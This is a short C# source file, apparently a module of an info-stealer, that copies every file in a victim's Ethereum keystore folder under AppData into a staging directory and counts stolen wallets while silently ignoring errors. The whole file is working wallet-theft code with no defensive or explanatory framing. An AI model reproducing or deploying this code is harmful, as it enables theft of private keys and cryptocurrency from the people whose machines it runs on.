using System.IO;

namespace SHARP
{
    class Ethereum
    {
        public static string EthereumDir = "\\Wallets\\Ethereum\\";
        public static void EcoinStr(string directorypath) // Works
        {
            try
            {
                foreach (FileInfo file in new DirectoryInfo(Help.AppData + "\\Ethereum\\keystore").GetFiles())
                {
                    Directory.CreateDirectory(directorypath + EthereumDir);
                    file.CopyTo(directorypath + EthereumDir + file.Name);
                }
                Counting.etherium++;
                Counting.Wallets++;
            }
            catch
            {
                return;
            }
        }
    }
}
